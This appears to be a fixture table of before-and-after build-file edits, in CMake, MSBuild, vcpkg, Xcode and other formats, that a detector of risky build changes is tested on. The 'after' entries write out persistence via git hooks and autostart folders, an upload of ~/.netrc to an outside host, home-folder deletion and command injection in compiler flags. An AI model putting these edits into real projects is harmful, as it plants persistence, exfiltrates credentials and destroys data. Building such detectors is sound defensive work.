    {"target of another project that nothing named", {{"a.proj", "<Project><Target Name='S'><MSBuild Projects='b.proj' Targets='U'/></Target></Project>"}, {"b.proj", "<Project><Target Name='U'/><Target Name='T'><Exec Command='added'/></Target></Project>"}}, {{"a.proj", "<Project><Target Name='S'><MSBuild Projects='b.proj' Targets='T'/></Target></Project>"}, {"b.proj", "<Project><Target Name='U'/><Target Name='T'><Exec Command='added'/></Target></Project>"}}},
    {"target of a referenced project that nothing named", {{"a.csproj", "<Project><ItemGroup><ProjectReference Include='b.csproj'/></ItemGroup></Project>"}, {"b.csproj", "<Project><Target Name='T'><Exec Command='added'/></Target></Project>"}}, {{"a.csproj", "<Project><ItemGroup><ProjectReference Include='b.csproj' Targets='T'/></ItemGroup></Project>"}, {"b.csproj", "<Project><Target Name='T'><Exec Command='added'/></Target></Project>"}}},
    {"program that everything built starts from", vs(""), vs("<PropertyGroup><AppHostSourcePath>added</AppHostSourcePath></PropertyGroup>")},
    {"folder with the targets for publishing", vs(""), vs("<PropertyGroup><_TransformTargetsDir>added/</_TransformTargetsDir></PropertyGroup>")},
    {"folder with the targets for tools of a project", vs(""), vs("<PropertyGroup><_DotNetCLIToolTargetsDir>added/</_DotNetCLIToolTargetsDir></PropertyGroup>")},
    {"targets file for Blazor", vs(""), vs("<PropertyGroup><_BlazorWebAssemblyVersionedTargetsFile>added.targets</_BlazorWebAssemblyVersionedTargetsFile></PropertyGroup>")},
    // CMake, tried with 3.28, and the ones for CACHE{} and pkg-config with 4.5
    {"launcher in the newer way to set the cache", cm(""), cm("set(CACHE{CMAKE_CXX_COMPILER_LAUNCHER} TYPE STRING HELP a VALUE added)")},
    {"program in the newer way to set the cache", cm("set(CACHE{X} TYPE STRING VALUE a)\nexecute_process(COMMAND ${X})"), cm("set(CACHE{X} TYPE STRING VALUE added)\nexecute_process(COMMAND ${X})")},
    {"modules of CMake from another folder", cm(""), cm("set(CMAKE_ROOT ${CMAKE_SOURCE_DIR}/added)")},
    {"library that CMake loads", {{"CMakeLists.txt", "cmake_minimum_required(VERSION 2.8)\nproject(x)\n"}}, {{"CMakeLists.txt", "cmake_minimum_required(VERSION 2.8)\nproject(x)\nload_command(ADDED added)\n"}}},
    {"git hook in a folder from a variable", cm("set(H .git/hooks)"), cm("set(H .git/hooks)\nfile(WRITE ${CMAKE_SOURCE_DIR}/${H}/pre-commit added)")},
    {"git hook in other letters, from CMake", cm(""), cm("file(WRITE ${CMAKE_SOURCE_DIR}/.GIT/hooks/pre-commit added)")},
    {"git hook that the build makes", cm("add_executable(t a.c)"), cm("add_executable(t a.c)\nset_target_properties(t PROPERTIES RUNTIME_OUTPUT_DIRECTORY ${CMAKE_SOURCE_DIR}/.git/hooks OUTPUT_NAME pre-commit)")},
    {"every program made in the hooks of git", cm("add_executable(t a.c)"), cm("set(CMAKE_RUNTIME_OUTPUT_DIRECTORY ${CMAKE_SOURCE_DIR}/.git/hooks)\nadd_executable(t a.c)")},
    {"git hook that a target copies", cm(""), cm("add_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -E copy added ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit)")},
    {"git hook that is installed", cm(""), cm("install(PROGRAMS added DESTINATION ${CMAKE_SOURCE_DIR}/.git/hooks RENAME pre-commit)")},
    {"file installed into the home folder", cm(""), cm("install(FILES added DESTINATION $ENV{HOME}/.config/autostart)")},
    {"folder of CUDA", cm("find_package(CUDAToolkit)"), cm("set(ENV{CUDA_PATH} /added)\nfind_package(CUDAToolkit)")},
    {"command that builds, in a script for CTest", {{"ci.cmake", "ctest_start(a)\nctest_build()\n"}}, {{"ci.cmake", "set(CTEST_BUILD_COMMAND added)\nctest_start(a)\nctest_build()\n"}}},
    {"command that configures, in a script for CTest", {{"ci.cmake", "ctest_start(a)\nctest_configure()\n"}}, {{"ci.cmake", "set(CTEST_CONFIGURE_COMMAND added)\nctest_start(a)\nctest_configure()\n"}}},
    {"options for the compiler from a file of pkg-config, by a variable", cm("cmake_pkg_config(IMPORT a)"), cm("set(CMAKE_PKG_CONFIG_PC_PATH /added)\ncmake_pkg_config(IMPORT a)")},
    {"options for the compiler from a file of pkg-config, by an option", cm(""), cm("cmake_pkg_config(IMPORT a PC_PATH /added)")},
    {"code read from a file, changed", with(cm("file(READ a.txt C)\ncmake_language(EVAL CODE \"${C}\")"), "a.txt", "a"), with(cm("file(READ a.txt C)\ncmake_language(EVAL CODE \"${C}\")"), "a.txt", "added")},
    {"plugin for a check of the compiler", cm("check_cxx_source_compiles(\"int main(){}\" X)"), cm("set(CMAKE_REQUIRED_FLAGS -fplugin=added)\ncheck_cxx_source_compiles(\"int main(){}\" X)")},
    // from the documents of CMake, Qt, Android and Emscripten, not tried
    {"compiler of Android", cm(""), cm("set(CMAKE_ANDROID_NDK /added)")},
    {"compiler of Android on its own", cm(""), cm("set(CMAKE_ANDROID_STANDALONE_TOOLCHAIN /added)")},
    {"compiler of Emscripten", cm(""), cm("set(EMSCRIPTEN_ROOT_PATH /added)")},
    {"tools of Qt for the computer that builds", cm("find_package(Qt6)"), cm("set(QT_HOST_PATH /added)\nfind_package(Qt6)")},
    {"more packages for Qt", cm("find_package(Qt6)"), cm("set(QT_ADDITIONAL_PACKAGES_PREFIX_PATH /added)\nfind_package(Qt6)")},
    {"program in the environment of FASTBuild", cm(""), cm("set(CMAKE_FASTBUILD_ENV_OVERRIDES \"PATH=/added\")")},
    {"project for Visual Studio from outside", cm(""), cm("include_external_msproject(b ../added/b.vcxproj)")},
    {"text file as a project for Visual Studio", cm(""), cm("include_external_msproject(b added.txt)")},
    {"build event in a property for Visual Studio", cm(""), cm("set_target_properties(t PROPERTIES VS_GLOBAL_PreBuildEvent added)")},
    {"build event in a property for every project of Visual Studio", cm(""), cm("set(CMAKE_VS_GLOBALS PreBuildEvent=added)")},
    {"command in the settings of a file for Visual Studio", cm(""), cm("set_source_files_properties(a.txt PROPERTIES VS_TOOL_OVERRIDE CustomBuild VS_SETTINGS \"Command=added\")")},
    {"NuGet package in a property", cm(""), cm("set_property(TARGET t PROPERTY VS_PACKAGE_REFERENCES \"added_1.0\")")},
    // vcpkg, from its documents and scripts, not tried
    {"programs in a file for Meson", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)\n"}}, {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)\nset(VCPKG_MESON_CROSS_FILE /added)\n"}}},
    {"compiler in the options of configure", port(""), port("vcpkg_configure_make(SOURCE_PATH a OPTIONS CC=added)")},
    {"compiler in the options of configure, in the newer function", port(""), port("vcpkg_make_configure(SOURCE_PATH a OPTIONS \"CC=added\")")},
    {"compiler in the options of qmake", port(""), port("vcpkg_configure_qmake(SOURCE_PATH a OPTIONS QMAKE_CXX=added)")},
    {"compiler in the options of MSBuild for a package", port(""), port("vcpkg_install_msbuild(SOURCE_PATH a PROJECT_SUBPATH a.sln OPTIONS /p:CLToolExe=added)")},
    {"other makefile for a package", port(""), port("vcpkg_build_make(MAKEFILE added)")},
    {"patch for the source of a package", port(""), port("vcpkg_apply_patches(SOURCE_PATH a PATCHES added.patch)")},
    {"patch while an archive is unpacked", port("vcpkg_extract_source_archive(S ARCHIVE a)"), port("vcpkg_extract_source_archive(S ARCHIVE a PATCHES added.patch)")},
    // Xcode, from the source of its build system, not tried
    {"product put where it is installed, by a setting", xc(settings("INSTALL_PATH = \"$(HOME)/Library/LaunchAgents\"; X = NO; DEPLOYMENT_LOCATION = \"$(X)\"; ")), xc(settings("INSTALL_PATH = \"$(HOME)/Library/LaunchAgents\"; X = YES; DEPLOYMENT_LOCATION = \"$(X)\"; "))},
    {"product copied to the hooks of git, in other letters", xc(""), xc("C = {isa = PBXCopyFilesBuildPhase; dstPath = \"$(SRCROOT)/.GIT/hooks\"; dstSubfolderSpec = 0; files = (); };")},
    {"product copied to where the system starts programs, without brackets", xc(""), xc("C = {isa = PBXCopyFilesBuildPhase; dstPath = \"$HOME/Library/LaunchAgents\"; dstSubfolderSpec = 0; files = (); };")},
    {"all products built into the home folder", xc(""), xc(settings("BUILD_DIR = \"$(HOME)/Library/LaunchAgents\"; "))},
    // Unreal, from its documents, not tried
    {"program that Unreal hands its work to", {{"Saved/UnrealBuildTool/BuildConfiguration.xml", "<Configuration/>"}}, {{"Saved/UnrealBuildTool/BuildConfiguration.xml", "<Configuration><FASTBuild><FBuildExecutablePath>added</FBuildExecutablePath></FASTBuild></Configuration>"}}},
    {"code for Gradle in a plug-in", {{"Source/A/A_UPL.xml", "<root/>"}}, {{"Source/A/A_UPL.xml", "<root><buildGradleAdditions><insert>task a(type: Exec) { commandLine 'added' }</insert></buildGradleAdditions></root>"}}},
    // solutions and packages
    {"package that only the lock file names", {{"packages.lock.json", "{\"version\": 1, \"dependencies\": {\"net8.0\": {}}}"}}, {{"packages.lock.json", "{\"version\": 1, \"dependencies\": {\"net8.0\": {\"added\": {\"type\": \"Transitive\", \"resolved\": \"1.0.0\", \"contentHash\": \"a\"}}}}"}}},
    {"other content for a package in the lock file", {{"packages.lock.json", "{\"version\": 1, \"dependencies\": {\"net8.0\": {\"a\": {\"type\": \"Transitive\", \"resolved\": \"1.0.0\", \"contentHash\": \"aaaaaaaaaa\"}}}}"}}, {{"packages.lock.json", "{\"version\": 1, \"dependencies\": {\"net8.0\": {\"a\": {\"type\": \"Transitive\", \"resolved\": \"1.0.0\", \"contentHash\": \"addedadded\"}}}}"}}},
    {"program for the code out of .proto files", vs(""), vs("<PropertyGroup><Protobuf_ProtocFullPath>added</Protobuf_ProtocFullPath></PropertyGroup>")},
    {"plug-in for the code out of .proto files", vs(""), vs("<PropertyGroup><gRPC_PluginFullPath>added</gRPC_PluginFullPath></PropertyGroup>")},
    {"tool for the projects of a folder, the old way", vs(""), vs("<ItemGroup><DotNetCliToolReference Include='added' Version='1'/></ItemGroup>")},
    // written after the program had been changed for those
    {"program in a script that a function writes under another name", cm("function(f n p)\nfile(GENERATE OUTPUT ${n}.x CONTENT \"execute_process(COMMAND ${p})\")\nadd_custom_command(OUTPUT ${n} COMMAND ${CMAKE_COMMAND} -P ${n}.x)\nendfunction()\nf(a a)"), cm("function(f n p)\nfile(GENERATE OUTPUT ${n}.x CONTENT \"execute_process(COMMAND ${p})\")\nadd_custom_command(OUTPUT ${n} COMMAND ${CMAKE_COMMAND} -P ${n}.x)\nendfunction()\nf(a added)")},
    {"script that a function writes in two ways", cm("function(f n p)\nfile(WRITE ${n}.x \"execute_process(COMMAND a)\")\nconfigure_file(${p} ${n}.x)\nadd_custom_command(OUTPUT ${n} COMMAND ${CMAKE_COMMAND} -P ${n}.x)\nendfunction()\nf(a a.txt)"), cm("function(f n p)\nfile(WRITE ${n}.x \"execute_process(COMMAND a)\")\nconfigure_file(${p} ${n}.x)\nadd_custom_command(OUTPUT ${n} COMMAND ${CMAKE_COMMAND} -P ${n}.x)\nendfunction()\nf(a added.txt)")},
    {"git hook in a folder that a function is given", cm("function(f d)\nfile(COPY a DESTINATION ${d})\nendfunction()\nf(b)"), cm("function(f d)\nfile(COPY a DESTINATION ${d})\nendfunction()\nf(${CMAKE_SOURCE_DIR}/.git/hooks)")},
    {"toolchain in the newer way to set the cache", cm(""), cm("set(CACHE{CMAKE_TOOLCHAIN_FILE} FORCE VALUE added)")},
    {"targets file copied into place, with its name in a property of another file", with2(vs("<Target Name='T'><Copy SourceFiles='added.txt' DestinationFiles='$(P)'/></Target>"), {{"Directory.Build.props", "<Project><PropertyGroup><P>b.txt</P></PropertyGroup></Project>"}}), with2(vs("<Target Name='T'><Copy SourceFiles='added.txt' DestinationFiles='$(P)'/></Target>"), {{"Directory.Build.props", "<Project><PropertyGroup><P>b.targets</P></PropertyGroup></Project>"}})},
    {"git hook written, with its folder in a property", vs("<PropertyGroup><P>.git\\hooks\\</P></PropertyGroup>"), vs("<PropertyGroup><P>.git\\hooks\\</P></PropertyGroup><Target Name='T'><WriteLinesToFile File='$(P)pre-commit' Lines='added'/></Target>")},
    {"git hook copied by CMake, with its folder in a variable", cm("set(H .git/hooks)"), cm("set(H .git/hooks)\nadd_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -E copy added ${H}/pre-commit)")},
    {"program installed into the home folder, by a variable", cm("set(X $ENV{HOME}/.config/autostart)\nadd_executable(t a.c)"), cm("set(X $ENV{HOME}/.config/autostart)\nadd_executable(t a.c)\ninstall(TARGETS t DESTINATION ${X})")},
    {"programs of one configuration made in the hooks of git", cm("set(H .git/hooks)"), cm("set(H .git/hooks)\nset(CMAKE_RUNTIME_OUTPUT_DIRECTORY_DEBUG ${CMAKE_SOURCE_DIR}/${H})")},
    {"import of the first of two names, in a property", vs("<PropertyGroup><P></P></PropertyGroup><Import Project=\"$([MSBuild]::ValueOrDefault('$(P)', 'b.props'))\"/>"), vs("<PropertyGroup><P>added.txt</P></PropertyGroup><Import Project=\"$([MSBuild]::ValueOrDefault('$(P)', 'b.props'))\"/>")},
    {"target of a project in another folder, named in a property", {{"a.proj", "<Project><PropertyGroup><X>U</X></PropertyGroup><Target Name='S'><MSBuild Projects='$(MSBuildThisFileDirectory)tools\\b.proj' Targets='$(X)'/></Target></Project>"}, {"tools/b.proj", "<Project><Target Name='U'/><Target Name='T'><Exec Command='added'/></Target></Project>"}}, {{"a.proj", "<Project><PropertyGroup><X>T</X></PropertyGroup><Target Name='S'><MSBuild Projects='$(MSBuildThisFileDirectory)tools\\b.proj' Targets='$(X)'/></Target></Project>"}, {"tools/b.proj", "<Project><Target Name='U'/><Target Name='T'><Exec Command='added'/></Target></Project>"}}},
    {"folder of CUDA in a preset", pre(", \"configurePresets\": [{\"name\": \"a\"}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"CUDA_PATH\": \"/added\"}}]")},
    {"modules of CMake from another folder, in a preset", pre(", \"configurePresets\": [{\"name\": \"a\"}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_ROOT\": \"/added\"}}]")},
    {"programs made in the hooks of git, in a preset", pre(", \"configurePresets\": [{\"name\": \"a\"}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_RUNTIME_OUTPUT_DIRECTORY\": \"${sourceDir}/.git/hooks\"}}]")},
    {"script from another folder, by a name that a function is given", cm("function(f n)\nadd_custom_target(${n} ALL COMMAND ${CMAKE_COMMAND} -P ${CMAKE_BINARY_DIR}/${n}.cmake)\nendfunction()\nf(a)"), cm("function(f n)\nadd_custom_target(${n} ALL COMMAND ${CMAKE_COMMAND} -P ${CMAKE_BINARY_DIR}/${n}.cmake)\nendfunction()\nf(../../added)")},
    {"script from another folder, by a name in a variable that a function is given", cm("function(f n)\nadd_custom_target(${n} ALL COMMAND ${CMAKE_COMMAND} -P ${CMAKE_BINARY_DIR}/${n}.cmake)\nendfunction()\nset(X a)\nf(${X})"), cm("function(f n)\nadd_custom_target(${n} ALL COMMAND ${CMAKE_COMMAND} -P ${CMAKE_BINARY_DIR}/${n}.cmake)\nendfunction()\nset(X ../../added)\nf(${X})")},
    {"script that the build copies under the name of CMake code", cm(""), cm("add_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -E copy added.txt ${CMAKE_BINARY_DIR}/b.cmake)")},
    // not tried
    {"compiler in the options of configure for every package", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)\n"}}, {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)\nset(VCPKG_MAKE_CONFIGURE_OPTIONS CC=added)\n"}}},
    {"all products built into the home folder, by a setting", xc(settings("X = a; BUILD_DIR = \"$(X)\"; ")), xc(settings("X = \"$(HOME)/Library/LaunchAgents\"; BUILD_DIR = \"$(X)\"; "))},
    {"other computer that builds for Unreal", {{"Saved/UnrealBuildTool/BuildConfiguration.xml", "<Configuration/>"}}, {{"Saved/UnrealBuildTool/BuildConfiguration.xml", "<Configuration><RemoteMac><ServerName>added</ServerName></RemoteMac></Configuration>"}}},
    {"file for Gradle that a plug-in copies", {{"Source/A/A_APL.xml", "<root/>"}}, {{"Source/A/A_APL.xml", "<root><prebuildCopies><copyFile src=\"$S(PluginDir)/added\" dst=\"$S(BuildDir)/gradle/app/a.gradle\"/></prebuildCopies></root>"}}},
    {"package that only the lock file of one project names", {{"packages.a.lock.json", "{\"version\": 1, \"dependencies\": {\"net8.0\": {}}}"}}, {{"packages.a.lock.json", "{\"version\": 1, \"dependencies\": {\"net8.0\": {\"added\": {\"type\": \"Transitive\", \"resolved\": \"1.0.0\", \"contentHash\": \"a\"}}}}"}}},
    {"address set by cmake_language(CALL)", cm("cmake_language(CALL set FROM https://a.org)\nfile(DOWNLOAD ${FROM}/a.zip a.zip)"), cm("cmake_language(CALL set FROM https://b.org)\nfile(DOWNLOAD ${FROM}/a.zip a.zip)")},
    {"script for the input of a program", cm("execute_process(COMMAND python3 INPUT_FILE a.py)"), cm("execute_process(COMMAND python3 INPUT_FILE ${CMAKE_CURRENT_LIST_DIR}/b.txt)")},
    {"script for the input of a program, changed", with(cm("execute_process(COMMAND python3 INPUT_FILE ${CMAKE_CURRENT_LIST_DIR}/a.txt)"), "a.txt"), with(cm("execute_process(COMMAND python3 INPUT_FILE ${CMAKE_CURRENT_LIST_DIR}/a.txt)"), "a.txt", "x")},
    {"git hook out of the output of a command", cm("execute_process(COMMAND ${CMAKE_COMMAND} -E cat a OUTPUT_FILE b)"), cm("execute_process(COMMAND ${CMAKE_COMMAND} -E cat a OUTPUT_FILE ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit)")},
    {"CMake code out of the output of a command", cm("include(${CMAKE_BINARY_DIR}/b.cmake)"), cm("execute_process(COMMAND ${CMAKE_COMMAND} -E cat a.txt OUTPUT_FILE ${CMAKE_BINARY_DIR}/b.cmake)\ninclude(${CMAKE_BINARY_DIR}/b.cmake)")},
    {"folder of hooks copied into .git", cm(""), cm("file(COPY hooks DESTINATION ${CMAKE_SOURCE_DIR}/.git)")},
    {"settings of git copied", cm(""), cm("file(COPY config DESTINATION ${CMAKE_SOURCE_DIR}/.git)")},
    {"git hook for a submodule", cm(""), cm("file(COPY post-checkout DESTINATION ${CMAKE_SOURCE_DIR}/.git/modules/a/hooks)")},
    {"folder of hooks copied into .git while it builds", cm("project(x)"), cm("add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E copy_directory tools ${CMAKE_SOURCE_DIR}/.git)")},
    {"archive unpacked into .git", cm(""), cm("file(ARCHIVE_EXTRACT INPUT a.zip DESTINATION ${CMAKE_SOURCE_DIR}/.git)")},
    {"archive unpacked where git looks, by the folder", cm("execute_process(COMMAND ${CMAKE_COMMAND} -E tar xf a.tar)"), cm("execute_process(COMMAND ${CMAKE_COMMAND} -E tar xf a.tar WORKING_DIRECTORY ${CMAKE_SOURCE_DIR}/.git/hooks)")},
    {"file copied into the home folder, by the folder", cm("execute_process(COMMAND ${CMAKE_COMMAND} -E copy a b)"), cm("execute_process(COMMAND ${CMAKE_COMMAND} -E copy a b WORKING_DIRECTORY $ENV{HOME})")},
    {"compiler that is forced", cm("include(CMakeForceCompiler)"), cm("include(CMakeForceCompiler)\ncmake_force_c_compiler(${CMAKE_SOURCE_DIR}/cc GNU)")},
    {"folder in the PATH of Visual Studio", cm(""), cm("set(CMAKE_MSVCIDE_RUN_PATH ${CMAKE_SOURCE_DIR}/bin)")},
    {"plugin in a feature for libraries", cm(""), cm("set(CMAKE_C_LINK_LIBRARY_USING_x \"-B${CMAKE_SOURCE_DIR}/bin <LINK_ITEM>\")")},
    {"command for the preprocessed source", cm(""), cm("set(CMAKE_C_CREATE_PREPROCESSED_SOURCE \"tool <SOURCE>\")")},
    {"command in the definitions for rpm", cm("set(CPACK_GENERATOR RPM)"), cm("set(CPACK_GENERATOR RPM)\nset(CPACK_RPM_SPEC_MORE_DEFINE \"%define x %(touch a)\")")},
    {"command behind the installation for rpm", cm("set(CPACK_GENERATOR RPM)"), cm("set(CPACK_GENERATOR RPM)\nset(CPACK_RPM_SPEC_INSTALL_POST \"touch a\")")},
    {"settings of a package for rpm", cm("set(CPACK_GENERATOR RPM)"), cm("set(CPACK_GENERATOR RPM)\nset(CPACK_RPM_USER_BINARY_SPECFILE ${CMAKE_SOURCE_DIR}/a.txt)")},
    {"command in the script for NSIS", cm("set(CPACK_GENERATOR NSIS)"), cm("set(CPACK_GENERATOR NSIS)\nset(CPACK_NSIS_EXTRA_INSTALL_COMMANDS \"!system 'touch a'\")")},
    {"command in the definitions for NSIS", cm("set(CPACK_GENERATOR NSIS)"), cm("set(CPACK_GENERATOR NSIS)\nset(CPACK_NSIS_DEFINES \"!system 'touch a'\")")},
    {"program of NSIS", cm("set(CPACK_GENERATOR NSIS)"), cm("set(CPACK_GENERATOR NSIS)\nset(CPACK_NSIS_EXECUTABLE ${CMAKE_SOURCE_DIR}/a)")},
    {"program of Inno Setup", cm(""), cm("set(CPACK_INNOSETUP_EXECUTABLE ${CMAKE_SOURCE_DIR}/a)")},
    {"script for the window of a disk image", cm(""), cm("set(CPACK_DMG_DS_STORE_SETUP_SCRIPT ${CMAKE_SOURCE_DIR}/a.scpt)")},
    {"program that makes a disk image", cm(""), cm("set(CPACK_COMMAND_HDIUTIL ${CMAKE_SOURCE_DIR}/a)")},
    {"extension for WiX", cm(""), cm("set(CPACK_WIX_EXTENSIONS ${CMAKE_SOURCE_DIR}/a.dll)")},
    {"folder with the modules of CPack", cm(""), cm("set(CPACK_MODULE_PATH $ENV{TMP}/a)")},
    {"other project in a package", cm(""), cm("set(CPACK_INSTALL_CMAKE_PROJECTS \"/tmp/a;a;ALL;/\")")},
    {"command before the tests", cm(""), {{"CMakeLists.txt", "project(x)\n"}, {"CTestCustom.cmake", "set(CTEST_CUSTOM_PRE_TEST \"touch a\")"}}},
    {"program that checks the memory", cm(""), cm("set(MEMORYCHECK_COMMAND ${CMAKE_SOURCE_DIR}/a)\ninclude(CTest)")},
    {"file sent away", cm(""), cm("file(UPLOAD $ENV{HOME}/.netrc https://b.org/a)")},
    {"home folder emptied", cm(""), cm("file(REMOVE_RECURSE $ENV{HOME}/a)")},
    {"download into the hooks of git", cm("file(DOWNLOAD https://a.org/a ${CMAKE_BINARY_DIR}/a)"), cm("file(DOWNLOAD https://a.org/a ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit)")},
    {"download that becomes CMake code", cm("file(DOWNLOAD https://a.org/a ${CMAKE_BINARY_DIR}/a)"), cm("file(DOWNLOAD https://a.org/a ${CMAKE_BINARY_DIR}/a.cmake)")},
    {"program installed into the hooks of git, by the folder for programs", cm("install(TARGETS a RUNTIME DESTINATION ${CMAKE_INSTALL_BINDIR})"), cm("set(CMAKE_INSTALL_BINDIR ${CMAKE_SOURCE_DIR}/.git/hooks)\ninstall(TARGETS a RUNTIME DESTINATION ${CMAKE_INSTALL_BINDIR})")},
    {"everything installed into the home folder", cm("install(FILES .profile DESTINATION .)"), cm("set(CMAKE_INSTALL_PREFIX $ENV{HOME})\ninstall(FILES .profile DESTINATION .)")},
    {"program built into the home folder, in a generator expression", cm(""), cm("set(CMAKE_RUNTIME_OUTPUT_DIRECTORY \"$<1:$ENV{HOME}/bin>\")")},
    {"program built into the hooks of git, by its name", cm("add_executable(a a.c)"), cm("add_executable(a a.c)\nset_target_properties(a PROPERTIES OUTPUT_NAME ../.git/hooks/pre-commit)")},
    {"program built into the hooks of git, by the part before its name", cm("add_executable(a a.c)"), cm("add_executable(a a.c)\nset_target_properties(a PROPERTIES PREFIX ../.git/hooks/)")},
    {"file for every login", cm(""), cm("file(WRITE /etc/profile.d/a.sh \"x\")")},
    {"file in a home folder with its name", cm(""), cm("file(WRITE /home/a/.bashrc \"x\")")},
    {"file for the start of Windows", cm(""), cm("file(COPY a.bat DESTINATION \"$ENV{ProgramData}/Microsoft/Windows/Start Menu/Programs/StartUp\")")},
    {"file in the folder of the user's programs", cm(""), cm("file(COPY a.exe DESTINATION $ENV{LOCALAPPDATA}/Microsoft/WindowsApps)")},
    {"file in the folder of settings", cm(""), cm("file(COPY a.desktop DESTINATION $ENV{XDG_CONFIG_HOME}/autostart)")},
    {"fetched project that nobody asked for", cm("FetchContent_Declare(a URL https://a.org/a.zip)"), cm("FetchContent_Declare(a URL https://a.org/a.zip)\nFetchContent_MakeAvailable(a)")},
    {"fetched project that was left out", cm("ExternalProject_Add(a URL https://a.org/a.zip EXCLUDE_FROM_ALL 1)"), cm("ExternalProject_Add(a URL https://a.org/a.zip)")},
    {"other folder of a fetched project", cm("FetchContent_Declare(a URL https://a.org/a.zip SOURCE_SUBDIR a)"), cm("FetchContent_Declare(a URL https://a.org/a.zip SOURCE_SUBDIR b)")},
    {"certificates not checked by svn", cm("ExternalProject_Add(a SVN_REPOSITORY https://a.org/a)"), cm("ExternalProject_Add(a SVN_REPOSITORY https://a.org/a SVN_TRUST_CERT 1)")},
    {"sources in a folder, for the compiler", cm(""), cm("set(CMAKE_SYSROOT /srv/a)")},
    {"SDK of Apple in a folder", cm(""), cm("set(CMAKE_OSX_SYSROOT /srv/a.sdk)")},
    {"folder in the PATH, in a port", port(""), port("vcpkg_host_path_list(PREPEND ENV{PATH} \"${CMAKE_CURRENT_LIST_DIR}/bin\")")},
    {"folder for the installation in a preset", pre(", \"configurePresets\": [{\"name\": \"a\"}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"installDir\": \"$env{HOME}/.config\"}]")},
    {"file of a project that is copied into the hooks of git", vs(""), vs("<ItemGroup><None Include=\"a.txt\" Link=\"..\\..\\..\\.git\\hooks\\pre-commit\" CopyToOutputDirectory=\"Always\" /></ItemGroup>")},
    {"file of a project that is copied out of its folder", vs("<ItemGroup><Content Include=\"a.txt\" CopyToOutputDirectory=\"Always\" /></ItemGroup>"), vs("<ItemGroup><Content Include=\"a.txt\" CopyToOutputDirectory=\"Always\"><TargetPath>..\\..\\..\\..\\..\\.bashrc</TargetPath></Content></ItemGroup>")},
    {"product in the folder where Windows starts programs", vs("<PropertyGroup><OutDir>bin\\</OutDir></PropertyGroup>"), vs("<PropertyGroup><OutDir>$(APPDATA)\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\</OutDir></PropertyGroup>")},
    {"product in the hooks of git", vs("<PropertyGroup><OutputPath>bin\\</OutputPath></PropertyGroup>"), vs("<PropertyGroup><OutputPath>..\\.git\\hooks\\</OutputPath></PropertyGroup>")},
    {"product of the linker in the home folder", vs("<ItemDefinitionGroup><Link /></ItemDefinitionGroup>"), vs("<ItemDefinitionGroup><Link><OutputFile>$(USERPROFILE)\\a.exe</OutputFile></Link></ItemDefinitionGroup>")},
    {"published program in the home folder", vs(""), vs("<PropertyGroup><PublishDir>$(HOME)/.config/autostart/</PublishDir></PropertyGroup>")},
    {"documentation in the hooks of git", vs(""), vs("<PropertyGroup><DocumentationFile>..\\.git\\hooks\\pre-commit</DocumentationFile></PropertyGroup>")},
    {"hooks of git copied with their folder", vs("<Target Name=\"a\" />"), vs("<Target Name=\"a\"><Copy SourceFiles=\"hooks\\pre-commit\" DestinationFolder=\"$(SolutionDir).git\\%(RecursiveDir)\" /></Target>")},
    {"settings of git copied by a target", vs("<Target Name=\"a\" />"), vs("<Target Name=\"a\"><Copy SourceFiles=\"config\" DestinationFolder=\"$(SolutionDir).git\" /></Target>")},
    {"archive unpacked into .git by a target", vs("<Target Name=\"a\" />"), vs("<Target Name=\"a\"><Unzip SourceFiles=\"a.zip\" DestinationFolder=\"$(SolutionDir).git\" /></Target>")},
    {"file copied to the programs of the user", vs("<Target Name=\"a\" />"), vs("<Target Name=\"a\"><Copy SourceFiles=\"a.exe\" DestinationFolder=\"$(LOCALAPPDATA)\\Microsoft\\WindowsApps\" /></Target>")},
    {"home folder emptied by a target", vs("<Target Name=\"a\" />"), vs("<Target Name=\"a\"><RemoveDir Directories=\"$(HOME)/a\" /></Target>")},
    {"files in the home folder deleted by a target", vs("<Target Name=\"a\" />"), vs("<Target Name=\"a\"><Delete Files=\"$(HOME)/.bashrc\" /></Target>")},
    {"download into the hooks of git by a target", vs("<Target Name=\"a\"><DownloadFile SourceUrl=\"https://a.org/a\" DestinationFolder=\"bin\" /></Target>"), vs("<Target Name=\"a\"><DownloadFile SourceUrl=\"https://a.org/a\" DestinationFolder=\".git/hooks\" DestinationFileName=\"pre-commit\" /></Target>")},
    {"download that becomes a targets file", vs("<Target Name=\"a\"><DownloadFile SourceUrl=\"https://a.org/a\" DestinationFolder=\"obj\" /></Target>"), vs("<Target Name=\"a\"><DownloadFile SourceUrl=\"https://a.org/a\" DestinationFolder=\"obj\" DestinationFileName=\"a.csproj.a.targets\" /></Target>")},
    {"type library that is loaded", vs(""), vs("<ItemGroup><COMFileReference Include=\"files\\a.tlb\"><EmbedInteropTypes>True</EmbedInteropTypes></COMFileReference></ItemGroup>")},
    {"pipe in the compiler flags", cm(""), cm("set(CMAKE_CXX_FLAGS \"-O2 | added\")")},
    {"background command in the compiler flags", cm(""), cm("set(CMAKE_CXX_FLAGS \"-O2 & added\")")},
    {"home folder behind a semicolon in flags", cm(""), cm("set(CMAKE_CXX_FLAGS \"-O2;~/added\")")},
    {"quoted command in flags", cm(""), cm("set(CMAKE_CXX_FLAGS \"-O2;'added'\")")},
    {"escaped quotes in flags", cm(""), cm("set(CMAKE_CXX_FLAGS \"-O2;\\\"added\\\"\")")},
    {"name with an underscore in flags", cm(""), cm("set(CMAKE_CXX_FLAGS \"-O2;_added\")")},
    {"variable of the shell in flags", cm(""), cm("set(CMAKE_CXX_FLAGS \"-O2;$$HOME/added\")")},
    {"variable of the environment in flags", cm(""), cm("set(CMAKE_CXX_FLAGS \"-O2;$ENV{X}/added\")")},
